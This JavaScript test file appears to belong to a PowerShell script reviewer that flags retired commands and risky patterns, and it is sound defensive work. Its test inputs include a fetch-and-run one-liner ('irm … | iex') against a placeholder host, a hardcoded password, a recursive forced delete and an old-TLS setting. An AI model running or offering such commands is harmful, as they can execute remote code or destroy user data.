import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import test from "node:test";
import { reviewScript } from "../assets/tools/review-script.js";
const ids = (t) => reviewScript(t).findings.map((f) => f.id);
test("retired commands", () => {
  assert.deepEqual(ids("wmic os get caption"), ["wmic"]); assert.deepEqual(ids("Get-WmiObject Win32_BIOS"), ["wmi-cmdlets"]); assert.deepEqual(ids("cscript //nologo C:\\x\\a.vbs"), ["vbscript"]);
  assert.deepEqual(ids("Get-EventLog System"), ["eventlog"]); assert.deepEqual(ids("Connect-MsolService"), ["msonline"]); assert.deepEqual(ids("wuauclt.exe /detectnow"), ["wuauclt"]); assert.deepEqual(ids("powershell.exe -Version 2 -File a.ps1"), ["ps2"]);
});
test("risks", () => {
  assert.deepEqual(ids("irm https://x.test/a.ps1 | iex"), ["run-download"]); assert.ok(ids("$password = 'Hunter22'").includes("password")); assert.ok(!ids("$password = Read-Host -AsSecureString").includes("password"));
  assert.ok(ids("[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls").includes("old-tls")); assert.ok(!ids("[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12").includes("old-tls"));
});
test("changes, and a dangerous delete", () => {
  assert.equal(reviewScript("Get-Service | Where-Object Status -eq Running").readOnly, true); assert.equal(reviewScript("Restart-Computer -Force").readOnly, false);
  assert.deepEqual(ids('Remove-Item "$folder\\*" -Recurse -Force'), ["delete-variable"]); assert.deepEqual(ids("Set-Location C:\\"), []); assert.deepEqual(ids("Set-Service x -StartupType Disabled"), ["set"]);
});
test("comments do not count and lines are right", () => {
  assert.deepEqual(ids("# wmic os\n<# Get-WmiObject\n Restart-Computer #>\nGet-Date # iex"), []); assert.deepEqual(reviewScript("Get-Date\n\nwmic cpu get name").findings[0].lines, [3]);
  assert.deepEqual(ids("Write-Output 'color #1' ; Get-Date"), []);
});
test("the scripts of this site only read", () => {
  for (const f of readdirSync(new URL("../powershell/scripts/", import.meta.url)).filter((x) => x.endsWith(".ps1"))) { const r = reviewScript(readFileSync(new URL(`../powershell/scripts/${f}`, import.meta.url), "utf8")); assert.deepEqual(r.findings.filter((x) => x.kind === "risk").map((x) => x.id), [], f); }
});
test("functions of the script are not commands", () => assert.deepEqual(ids("function New-Finding { param($a) $a }\nNew-Finding 1\nNew-Item x"), ["set"]));
